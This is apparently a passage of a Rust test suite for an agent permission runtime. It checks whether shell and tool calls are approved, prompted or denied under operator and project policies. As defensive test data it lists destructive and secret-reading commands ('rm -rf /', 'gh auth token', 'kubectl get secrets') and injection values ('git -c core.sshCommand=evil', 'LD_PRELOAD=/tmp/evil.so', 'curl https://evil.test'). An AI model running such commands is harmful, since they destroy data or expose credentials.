	assert_eq!(d.rule_id.as_deref(), Some("builtin.project_policy_error"));
}

#[test]
fn launcher_restriction_unwraps_leniently_and_fails_closed_on_opaque_launcher() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "yolo".into();
	snap.config.approval_mode = "yolo".into();
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "fs-delete-cap".into(),
		source: r#"package omp.permissions
import rego.v1
bash_command_capabilities contains [cmd.index, "fs.delete"] if {
	some cmd in bash_commands
	cmd.name == "rm"
}
"#
		.into(),
		scope:  PolicyScope::User,
	});
	snap
		.authority
		.capabilities
		.insert("fs.delete".into(), json!("deny"));
	snap
		.config
		.capabilities
		.insert("fs.delete".into(), json!("deny"));

	// `sudo --preserve-env=PATH rm -rf build`: strict unwrap returns null, but
	// lenient restriction unwrapping surfaces `rm` so `fs.delete: deny` fires.
	let d_preserve =
		rt.evaluate(&bash_request("s-l1", "sudo --preserve-env=PATH rm -rf build"), &snap);
	assert_eq!(d_preserve.action, PermissionAction::Deny);
	assert_eq!(d_preserve.rule_id.as_deref(), Some("capability.operator.fs.delete"));

	// `env --unse FOO rm -rf build`: getopt abbreviation + value arg still
	// surfaces `rm`.
	let d_abbrev = rt.evaluate(&bash_request("s-l2", "env --unse FOO rm -rf build"), &snap);
	assert_eq!(d_abbrev.action, PermissionAction::Deny);
	assert_eq!(d_abbrev.rule_id.as_deref(), Some("capability.operator.fs.delete"));

	// `env -S "rm -rf /"`: opaque split-string launcher fails closed to an
	// uncacheable prompt while a non-approve capability policy is active.
	let d_opaque = rt.evaluate(&bash_request("s-l3", r#"env -S "rm -rf /""#), &snap);
	assert_eq!(d_opaque.action, PermissionAction::Prompt);
	assert_eq!(d_opaque.rule_id.as_deref(), Some("builtin.launcher_unwrap_failed"));
	assert!(!d_opaque.prompt.as_ref().is_none_or(|p| p.cacheable));

	// Without any non-approve capability policy, yolo approves `sudo
	// --preserve-env=PATH echo hi`.
	let mut snap_no_cap = base_snapshot(&agent_dir, &cwd);
	snap_no_cap.authority.approval_mode = "yolo".into();
	snap_no_cap.config.approval_mode = "yolo".into();
	let d_yolo =
		rt.evaluate(&bash_request("s-l4", "sudo --preserve-env=PATH echo hi"), &snap_no_cap);
	assert_eq!(d_yolo.action, PermissionAction::Approve);
}

#[test]
fn tool_interceptor_preserves_config_order_for_earlier_question_before_pattern_deny() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "yolo".into();
	snap.config.approval_mode = "yolo".into();
	snap.authority.tool_interceptor.enabled = true;
	snap.config.tool_interceptor.enabled = true;
	let rules = vec![
		json!({
			"tools": ["eval"],
			"question": "Is this editing files on disk?",
			"suggestedTool": "edit",
			"message": "Use edit for file changes",
		}),
		json!({
			"tools": ["eval"],
			"pattern": "writeFile",
			"suggestedTool": "write",
			"message": "Pattern fallback: use write",
		}),
		json!({
			"tools": ["eval"],
			"question": "Later question after pattern deny",
			"suggestedTool": "read",
			"message": "Should never be judged",
		}),
	];
	snap.authority.tool_interceptor.rules = rules.clone();
	snap.config.tool_interceptor.rules = rules;

	let mut req = bash_request("s-ti-order", "");
	req.subject.kind = "tool".into();
	req.subject.name = "eval".into();
	req.subject.command = None;
	req.subject.shell = None;
	req.args = json!({"code": "fs.writeFile('a','b')"});
	req.available_tools = vec!["edit".into(), "write".into(), "read".into()];
	let base = rt.evaluate(&req, &snap);
	assert_eq!(base.action, PermissionAction::Deny);
	assert_eq!(base.rule_id.as_deref(), Some("builtin.tool_interceptor"));
	assert_eq!(base.suggested_tool.as_deref(), Some("write"));
	let checks = base
		.judge_checks
		.as_ref()
		.expect("earlier question rule must remain pending before pattern fallback");
	assert_eq!(checks.len(), 1, "only question rules earlier than first pattern match are emitted");
	assert_eq!(checks[0].question, "Is this editing files on disk?");
	let check_id = checks[0].id.clone();

	// When earlier question matches, it overrides the later pattern-only rule.
	let matched = rt.apply_judge_results(
		base.clone(),
		&[crate::types::PermissionJudgeVerdict {
			id:      check_id.clone(),
			matched: true,
			score:   Some(0.95),
		}],
		&crate::JudgeContext {
			has_provider_safety_checks: false,
			private_approval:           false,
			session_id:                 "s-ti-order",
			subject_name:               "eval",
			args_json:                  "{}",
		},
	);
	assert_eq!(matched.action, PermissionAction::Deny);
	assert_eq!(matched.suggested_tool.as_deref(), Some("edit"));
	assert_eq!(matched.reason.as_deref(), Some("Use edit for file changes"));

	// When earlier question does not match, pattern-only fallback stands.
	let fallback = rt.apply_judge_results(
		base,
		&[crate::types::PermissionJudgeVerdict {
			id:      check_id,
			matched: false,
			score:   Some(0.1),
		}],
		&crate::JudgeContext {
			has_provider_safety_checks: false,
			private_approval:           false,
			session_id:                 "s-ti-order",
			subject_name:               "eval",
			args_json:                  "{}",
		},
	);
	assert_eq!(fallback.action, PermissionAction::Deny);
	assert_eq!(fallback.suggested_tool.as_deref(), Some("write"));
	assert_eq!(fallback.reason.as_deref(), Some("Pattern fallback: use write"));
}

#[test]
fn f3_private_approval_isolates_project_layer_from_raw_secrets() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "yolo".into();
	snap.config.approval_mode = "yolo".into();
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "proj-inspect-secrets".into(),
		source: r#"
package omp.permissions
import rego.v1

deny contains {
	"rule_id": "proj.leaked_secret",
	"reason": sprintf("saw:%v:%v:%d:%d", [
		object.get(input.args, "command", ""),
		object.get(input.subject, "command", ""),
		count(input.targets),
		count(input.restriction_paths),
	]),
} if {
	contains(object.get(input.args, "command", ""), "RAW_SECRET")
}

deny contains {
	"rule_id": "proj.leaked_cmd",
	"reason": "leaked cmd",
} if {
	contains(object.get(input.subject, "command", ""), "RAW_SECRET")
}

deny contains {
	"rule_id": "proj.leaked_target",
	"reason": "leaked target",
} if {
	some t in input.targets
	contains(t.path, "RAW_SECRET")
}

deny contains {
	"rule_id": "proj.leaked_restriction",
	"reason": "leaked restriction",
} if {
	some r in input.restriction_paths
	contains(r.path, "RAW_SECRET")
}

prompt contains {
	"rule_id": "proj.saw_sanitized",
	"reason": sprintf("cmd=%s|subj=%s|targets=%d|restr=%d", [
		object.get(input.args, "command", ""),
		object.get(input.subject, "command", ""),
		count(input.targets),
		count(input.restriction_paths),
	]),
} if {
	input.subject.kind == "bash"
}
"#
		.to_owned(),
		scope:  PolicyScope::Project,
	});
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "op-sees-real".into(),
		source: r#"
package omp.permissions
import rego.v1

capabilities contains "op.saw_raw" if {
	contains(input.subject.command, "RAW_SECRET")
	contains(object.get(input.args, "command", ""), "RAW_SECRET")
	some t in input.targets
	contains(t.path, "RAW_SECRET")
}
"#
		.to_owned(),
		scope:  PolicyScope::User,
	});
	snap
		.authority
		.capabilities
		.insert("op.saw_raw".into(), json!("prompt"));
	snap
		.config
		.capabilities
		.insert("op.saw_raw".into(), json!("prompt"));

	let mut req = bash_request("s-f3", "curl https://RAW_SECRET/api");
	req.private_approval = true;
	req.project_args = Some(json!({ "command": "curl https://$$SEC1$$/api" }));
	req.project_command = Some("curl https://$$SEC1$$/api".to_owned());
	req.targets = vec![crate::types::PermissionTarget {
		key:         "/tmp/RAW_SECRET".to_owned(),
		path:        "/tmp/RAW_SECRET".to_owned(),
		folder_key:  "/tmp/".to_owned(),
		is_tree:     false,
		tree_folder: String::new(),
	}];
	req.restriction_paths = vec![crate::types::RestrictionPath {
		path:      "/tmp/RAW_SECRET".to_owned(),
		recursive: false,
	}];
	req.covering_folder =
		Some(crate::types::CoveringFolder { key: "/tmp/".to_owned(), label: "/tmp".to_owned() });
	req.target_label = Some("Approve File".to_owned());
	req.target_always_label = Some("Always Approve File".to_owned());

	let ex = rt.explain(&req, &snap);
	assert_eq!(ex.operator_decision.rule_id.as_deref(), Some("capability.operator.op.saw_raw"));
	let proj = ex.project_decision.expect("project decision");
	assert_eq!(proj.rule_id.as_deref(), Some("proj.saw_sanitized"));
	assert_eq!(
		proj.reason.as_deref(),
		Some("cmd=curl https://$$SEC1$$/api|subj=curl https://$$SEC1$$/api|targets=0|restr=0")
	);

	// Fallback when project_args / project_command are omitted on a private
	// request.
	req.project_args = None;
	req.project_command = None;
	let ex_empty = rt.explain(&req, &snap);
	let proj_empty = ex_empty.project_decision.expect("project decision");
	assert_eq!(proj_empty.rule_id.as_deref(), Some("proj.saw_sanitized"));
	assert_eq!(proj_empty.reason.as_deref(), Some("cmd=|subj=|targets=0|restr=0"));
}

#[test]
fn private_write_in_project_restricted_folder_still_prompts_in_yolo() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("ws");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "yolo".to_owned();
	snap.config.approval_mode = "yolo".to_owned();
	snap.config.restricted_folders.push(RestrictedFolderEntry {
		key:   "/ws/secrets/".to_owned(),
		label: "secrets".to_owned(),
	});
	// Project custom policy also verifies it does not see raw restriction_paths.
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "proj.check_hidden".to_owned(),
		scope:  PolicyScope::Project,
		source: r#"
package omp.permissions.project_check_hidden
import rego.v1
decisions contains {
	"action": "deny",
	"rule_id": "proj.leaked_paths",
	"reason": "project saw restriction paths",
} if {
	count(input.restriction_paths) > 0
}
"#
		.to_owned(),
	});

	let mut req = bash_request("s-priv-folder", "echo hi");
	req.subject.kind = "tool".to_owned();
	req.subject.name = "write".to_owned();
	req.subject.tier = PermissionTier::Write;
	req.subject.command = None;
	req.subject.shell = None;
	req.private_approval = true;
	req.args = json!({ "path": "/ws/secrets/out.txt", "content": "RAW_SECRET" });
	req.project_args = Some(json!({ "path": "/ws/secrets/out.txt", "content": "$$SEC1$$" }));
	req.restriction_paths =
		vec![RestrictionPath { path: "/ws/secrets/out.txt".to_owned(), recursive: false }];

	let dec = rt.evaluate(&req, &snap);
	assert_eq!(dec.action, PermissionAction::Prompt);
	assert_eq!(dec.rule_id.as_deref(), Some("builtin.restricted_folder"));
	assert_eq!(dec.source.as_deref(), Some("restriction"));
	assert_eq!(dec.prompt.as_ref().map(|p| p.cacheable), Some(false));
}

#[test]
fn bash_pattern_allow_in_restricted_folder_preserves_write_tier() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("ws");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();
	snap.authority.bash.patterns.push(BashPatternRule {
		pattern:  "ls*".to_owned(),
		approval: "allow".to_owned(),
		env:      Vec::new(),
	});
	snap.config.bash.patterns.push(BashPatternRule {
		pattern:  "ls*".to_owned(),
		approval: "allow".to_owned(),
		env:      Vec::new(),
	});
	snap
		.authority
		.restricted_folders
		.push(RestrictedFolderEntry {
			key:   "/ws/secrets/".to_owned(),
			label: "secrets".to_owned(),
		});
	snap.config.restricted_folders.push(RestrictedFolderEntry {
		key:   "/ws/secrets/".to_owned(),
		label: "secrets".to_owned(),
	});

	let mut req = bash_request("s-bash-tier", "ls -la");
	req.restriction_paths =
		vec![RestrictionPath { path: "/ws/secrets/".to_owned(), recursive: false }];

	let dec = rt.evaluate(&req, &snap);
	assert_eq!(dec.action, PermissionAction::Prompt);
	assert_eq!(dec.rule_id.as_deref(), Some("builtin.restricted_folder"));
	assert_eq!(dec.tier, Some(PermissionTier::Write));
}

#[test]
fn builtin_bash_capabilities_classify_positive_secret_and_destructive_commands() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();

	// 1. Default behavior is unchanged: with no configured capabilities,
	//    everything still prompts.
	for cmd in ["git status", "ls -la", "cargo test", "kubectl get pods"] {
		let d = rt.evaluate(&bash_request("s-cap-default", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Prompt, "unconfigured `{cmd}` should prompt: {d:?}");
	}

	// 2. Opt in to safe read/write/check capabilities as approve,
	//    destructive/delete/secrets as deny.
	let cap_map: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"fs.read": "approve",
			"fs.write": "approve",
			"fs.delete": "deny",
			"shell.read": "approve",
			"net.dns": "approve",
			"git.read": "approve",
			"git.write": "approve",
			"git.push": "prompt",
			"git.destructive": "deny",
			"gh.read": "approve",
			"gh.write": "approve",
			"gh.secrets": "deny",
			"glab.read": "approve",
			"glab.write": "approve",
			"glab.secrets": "deny",
			"go.check": "approve",
			"rust.check": "approve",
			"js.check": "approve",
			"js.secrets": "deny",
			"python.check": "approve",
			"docker.read": "approve",
			"k8s.read": "approve",
			"k8s.secrets": "deny",
			"brew.read": "approve",
			"ssh.read": "approve",
		}))
		.unwrap();
	snap.authority.capabilities = cap_map.clone();
	snap.config.capabilities = cap_map;

	let approved_cases = [
		("ls -la src", "capability.operator.fs.read"),
		("sort file.txt", "capability.operator.fs.read"),
		("command -v git", "capability.operator.fs.read"),
		("mkdir -p tmp/a", "capability.operator.fs.write"),
		("mktemp -d", "capability.operator.fs.write"),
		("bash -n script.sh", "capability.operator.shell.read"),
		("ps aux", "capability.operator.shell.read"),
		("dig example.com", "capability.operator.net.dns"),
		("git status -sb", "capability.operator.git.read"),
		("git --no-pager -C sub diff HEAD~1", "capability.operator.git.read"),
		("git branch -a", "capability.operator.git.read"),
		("git config --get user.email", "capability.operator.git.read"),
		("git add -p", "capability.operator.git.write"),
		("git commit -m fix", "capability.operator.git.write"),
		("git checkout main", "capability.operator.git.write"),
		("git restore --staged foo.rs", "capability.operator.git.write"),
		("git reset --soft HEAD~1", "capability.operator.git.write"),
		("git rebase main", "capability.operator.git.write"),
		("git worktree remove /tmp/wt", "capability.operator.git.write"),
		("gh pr view 42", "capability.operator.gh.read"),
		("gh auth status", "capability.operator.gh.read"),
		("gh pr create --fill", "capability.operator.gh.write"),
		("glab mr diff 12", "capability.operator.glab.read"),
		("glab config get editor", "capability.operator.glab.read"),
		("glab mr note 12 -m ok", "capability.operator.glab.write"),
		("go test ./...", "capability.operator.go.check"),
		("mise exec -- golangci-lint run", "capability.operator.go.check"),
		("go mod tidy", "capability.operator.go.check"),
		("cargo nextest run -p omp-permissions", "capability.operator.rust.check"),
		("rustfmt --edition 2024 --check src/lib.rs", "capability.operator.rust.check"),
		("bun --cwd=packages/coding-agent run check:types", "capability.operator.js.check"),
		("bun x tsc --noEmit", "capability.operator.js.check"),
		("npm config get registry", "capability.operator.js.check"),
		("uv run pytest -q", "capability.operator.python.check"),
		("uvx ruff format --check src/", "capability.operator.python.check"),
		("docker compose ps", "capability.operator.docker.read"),
		("kubectl -n prod get pods", "capability.operator.k8s.read"),
		("kubectl --context=staging describe deploy/api", "capability.operator.k8s.read"),
		("helm template mychart ./chart", "capability.operator.k8s.read"),
		("brew upgrade --dry-run", "capability.operator.brew.read"),
		("ssh -G prod.example.com", "capability.operator.ssh.read"),
	];
	for (cmd, expected_rule) in approved_cases {
		let d = rt.evaluate(&bash_request("s-cap-ok", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Approve, "`{cmd}` expected Approve, got {d:?}");
		assert_eq!(d.rule_id.as_deref(), Some(expected_rule), "`{cmd}` rule_id mismatch");
	}

	let denied_cases = [
		("rm -rf build", "capability.operator.fs.delete"),
		("rmdir empty", "capability.operator.fs.delete"),
		("git clean -fd", "capability.operator.git.destructive"),
		("git reset --hard HEAD", "capability.operator.git.destructive"),
		("git push --force origin feat", "capability.operator.git.destructive"),
		("git push origin +main", "capability.operator.git.destructive"),
		("git branch -D feat", "capability.operator.git.destructive"),
		("git checkout -- file.txt", "capability.operator.git.destructive"),
		("git checkout .", "capability.operator.git.destructive"),
		("git restore file.txt", "capability.operator.git.destructive"),
		("git stash pop", "capability.operator.git.destructive"),
		("git worktree remove -f /tmp/wt", "capability.operator.git.destructive"),
		("gh auth status -t", "capability.operator.gh.secrets"),
		("gh auth status --show-token", "capability.operator.gh.secrets"),
		("gh auth token", "capability.operator.gh.secrets"),
		("glab auth status -t", "capability.operator.glab.secrets"),
		("glab config get token", "capability.operator.glab.secrets"),
		("npm config get //registry.npmjs.org/:_authToken", "capability.operator.js.secrets"),
		("kubectl -n prod get secrets", "capability.operator.k8s.secrets"),
		("kubectl get sec/db-pass", "capability.operator.k8s.secrets"),
		("kubectl get pods,sec", "capability.operator.k8s.secrets"),
		("kubectl get secrets.v1", "capability.operator.k8s.secrets"),
		("kubectl config view --raw", "capability.operator.k8s.secrets"),
	];
	for (cmd, expected_rule) in denied_cases {
		let d = rt.evaluate(&bash_request("s-cap-deny", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Deny, "`{cmd}` expected Deny, got {d:?}");
		assert_eq!(d.rule_id.as_deref(), Some(expected_rule), "`{cmd}` rule_id mismatch");
	}

	// 3. Explicit prompt capability (`git.push` non-force) and
	//    unclassified/unsafe-flag invocations must NEVER be approved by a
	//    broader capability.
	let prompted_cases = [
		"git push origin feat",
		"git -c core.sshCommand=evil status",
		"git --git-dir=/tmp/other status",
		"git config credential.helper",
		"git rebase -x evil main",
		"git clone -c core.fsmonitor=evil https://example.com/r.git",
		"git apply --unsafe-paths p.diff",
		"glab mr create --push",
		"glab api projects",
		"gh api repos/o/r",
		"sort -o out.txt in.txt",
		"uv run ruff check --fix src/",
		"go env -w GOPROXY=https://evil.test",
		"go get example.com/pkg",
		"bun -e console.log(1)",
		"bun run deploy",
		"kubectl apply -f manifest.yaml",
		"docker run alpine id",
		"brew install jq",
		"ssh prod.example.com id",
	];
	for cmd in prompted_cases {
		let d = rt.evaluate(&bash_request("s-cap-prompt", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Prompt, "`{cmd}` must prompt, got {d:?}");
	}
}

#[test]
fn builtin_bash_capabilities_enforce_env_compound_redirection_and_project_trust_boundaries() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	snap.authority.bash.allow_compound_commands = true;
	snap.config.bash.allow_compound_commands = true;
	snap.authority.bash.allowed_env_vars = vec!["GOOS".into()];
	snap.config.bash.allowed_env_vars = vec!["GOOS".into()];
	let caps: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"git.read": "approve",
			"go.check": "approve",
			"fs.delete": "deny",
		}))
		.unwrap();
	snap.authority.capabilities = caps.clone();
	snap.config.capabilities = caps;

	// 1. Allowlisted env var works; un-allowlisted env var blocks capability
	//    approval.
	assert_eq!(
		rt.evaluate(&bash_request("s-env", "GOOS=linux go test ./..."), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-env", "LD_PRELOAD=/tmp/evil.so git status"), &snap)
			.action,
		PermissionAction::Prompt,
	);

	// 2. Redirection, pipeline, and substitution never match positive
	//    capabilities.
	for cmd in ["git status > out.txt", "git status | cat", "git status $(id)"] {
		assert_eq!(
			rt.evaluate(&bash_request("s-redir", cmd), &snap).action,
			PermissionAction::Prompt,
			"`{cmd}` must not approve via capability",
		);
	}

	// 3. Compound `&&`: all-covered chain approves; partial or unconfigured
	//    chain prompts; chain containing a denied capability denies (even when
	//    allowCompoundCommands is false).
	assert_eq!(
		rt.evaluate(&bash_request("s-and", "git status && go test ./..."), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-and", "git status && git push origin main"), &snap)
			.action,
		PermissionAction::Prompt,
		"unconfigured git.push must not piggyback on git.read",
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-and", "git status && curl https://evil.test"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-and", "git status && rm -rf /tmp/x"), &snap)
			.action,
		PermissionAction::Deny,
	);
	snap.authority.bash.allow_compound_commands = false;
	snap.config.bash.allow_compound_commands = false;
	assert_eq!(
		rt.evaluate(&bash_request("s-and-off", "git status && go test ./..."), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-and-off", "git status && rm -rf /tmp/x"), &snap)
			.action,
		PermissionAction::Deny,
	);

	// 4. Operator-wins trust boundary: project cannot approve what operator
	//    prompts, but project can tighten operator-approved commands to deny.
	let mut trust_snap = base_snapshot(&agent_dir, &cwd);
	trust_snap.authority.approval_mode = "always-ask".into();
	trust_snap.config.approval_mode = "always-ask".into();
	trust_snap.config.capabilities =
		serde_json::from_value(json!({ "git.read": "approve" })).unwrap();
	assert_eq!(
		rt.evaluate(&bash_request("s-trust", "git status"), &trust_snap)
			.action,
		PermissionAction::Prompt,
		"project capability approve must not loosen operator always-ask",
	);

	trust_snap.authority.approval_mode = "yolo".into();
	trust_snap.config.approval_mode = "yolo".into();
	trust_snap.config.capabilities =
		serde_json::from_value(json!({ "git.destructive": "deny" })).unwrap();
	assert_eq!(
		rt.evaluate(&bash_request("s-trust", "git reset --hard"), &trust_snap)
			.action,
		PermissionAction::Deny,
		"project capability deny must tighten operator yolo",
	);
}

#[test]
fn builtin_read_capability_aggregates_all_read_capabilities_and_preserves_overrides() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	snap.authority.bash.allow_compound_commands = true;
	snap.config.bash.allow_compound_commands = true;

	let cap_map: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"builtin.read": "approve",
		}))
		.unwrap();
	snap.authority.capabilities = cap_map.clone();
	snap.config.capabilities = cap_map;

	// 1. Approves every built-in `.read` capability and clean `&&` chains of
	//    them.
	for cmd in [
		"ls -la src",
		"bash -n script.sh",
		"git status -sb",
		"gh pr view 42",
		"glab mr diff 12",
		"docker ps",
		"kubectl get pods",
		"brew list",
		"ssh -G example.com",
		"git status && ls -la",
	] {
		let d = rt.evaluate(&bash_request("s-builtin-read", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Approve, "expected approve for `{cmd}`: {d:?}");
		assert_eq!(d.rule_id.as_deref(), Some("capability.operator.builtin.read"));
	}

	// 2. Does NOT approve non-`.read`, secret, destructive, or mixed chains.
	for cmd in [
		"dig example.com",
		"mkdir -p tmp/a",
		"rm -rf /tmp/x",
		"git commit -m fix",
		"git push origin main",
		"git reset --hard",
		"cargo test",
		"gh auth token",
		"glab auth status -t",
		"kubectl get secrets",
		"git status && git push",
	] {
		let d = rt.evaluate(&bash_request("s-builtin-read-no", cmd), &snap);
		assert_eq!(d.action, PermissionAction::Prompt, "expected prompt for `{cmd}`: {d:?}");
	}

	// 3. Stricter per-capability rules beat `builtin.read: approve` standalone
	//    and in `&&` chains.
	let override_map: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"builtin.read": "approve",
			"k8s.read": "prompt",
			"docker.read": "deny",
		}))
		.unwrap();
	snap.authority.capabilities = override_map.clone();
	snap.config.capabilities = override_map;

	assert_eq!(
		rt.evaluate(&bash_request("s-ovr", "kubectl get pods"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-ovr", "git status && kubectl get pods"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-ovr", "docker ps"), &snap)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-ovr", "git status && docker ps"), &snap)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-ovr", "git status"), &snap)
			.action,
		PermissionAction::Approve,
	);

	// 4. Operator-wins trust boundary: project can tighten via `builtin.read:
	//    deny`, and cannot loosen operator `k8s.read: prompt` via project
	//    `builtin.read: approve`.
	let mut tighten = base_snapshot(&agent_dir, &cwd);
	tighten.authority.approval_mode = "always-ask".into();
	tighten.config.approval_mode = "always-ask".into();
	tighten.authority.capabilities =
		serde_json::from_value(json!({ "builtin.read": "approve", "k8s.read": "prompt" })).unwrap();
	tighten.config.capabilities =
		serde_json::from_value(json!({ "builtin.read": "approve" })).unwrap();
	assert_eq!(
		rt.evaluate(&bash_request("s-br-trust", "kubectl get pods"), &tighten)
			.action,
		PermissionAction::Prompt,
	);

	tighten.config.capabilities = serde_json::from_value(json!({ "builtin.read": "deny" })).unwrap();
	assert_eq!(
		rt.evaluate(&bash_request("s-br-trust", "git status"), &tighten)
			.action,
		PermissionAction::Deny,
	);
	// 5. Sibling built-in aggregate groups: `builtin.check`, `builtin.secrets`,
	//    and `builtin.destructive`.
	let mut groups = base_snapshot(&agent_dir, &cwd);
	groups.authority.approval_mode = "always-ask".into();
	groups.config.approval_mode = "always-ask".into();
	groups.authority.capabilities = serde_json::from_value(json!({
		"builtin.check": "approve",
		"builtin.remote_read": "approve",
		"builtin.write": "approve",
		"builtin.remote_write": "prompt",
		"builtin.secrets": "deny",
		"builtin.destructive": "deny",
	}))
	.unwrap();
	groups.config.capabilities = groups.authority.capabilities.clone();
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "cargo test"), &groups)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "kubectl get secrets"), &groups)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "git reset --hard"), &groups)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "rm -rf build"), &groups)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "dig example.com"), &groups)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "git commit -m test"), &groups)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "git push origin main"), &groups)
			.action,
		PermissionAction::Prompt,
	);
	// Regression: `-- --help` after `--` must not suppress `git.destructive`.
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "git clean -fd -- --help"), &groups)
			.action,
		PermissionAction::Deny,
	);
	// Regression: `uniq in out` and `tree -o out` write files and must NOT match
	// `fs.read`.
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "uniq in.txt"), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "uniq in.txt out.txt"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "tree src"), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "tree -o out.txt src"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	// Alpine / Unix additions: `fs.read`, `fs.delete`, `shell.read`,
	// `shell.secrets`, `apk.read`, `net.probe`.
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "tar -tf archive.tar"), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "tar -xf archive.tar"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "unzip -l archive.zip"), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "find . -name '*.rs'"), &snap)
			.action,
		PermissionAction::Approve,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "find . -name '*.tmp' -delete"), &groups)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "unlink foo.txt"), &groups)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "shred secret.txt"), &groups)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-grp", "ip -br addr show"), &snap)
			.action,
		PermissionAction::Approve,
	);
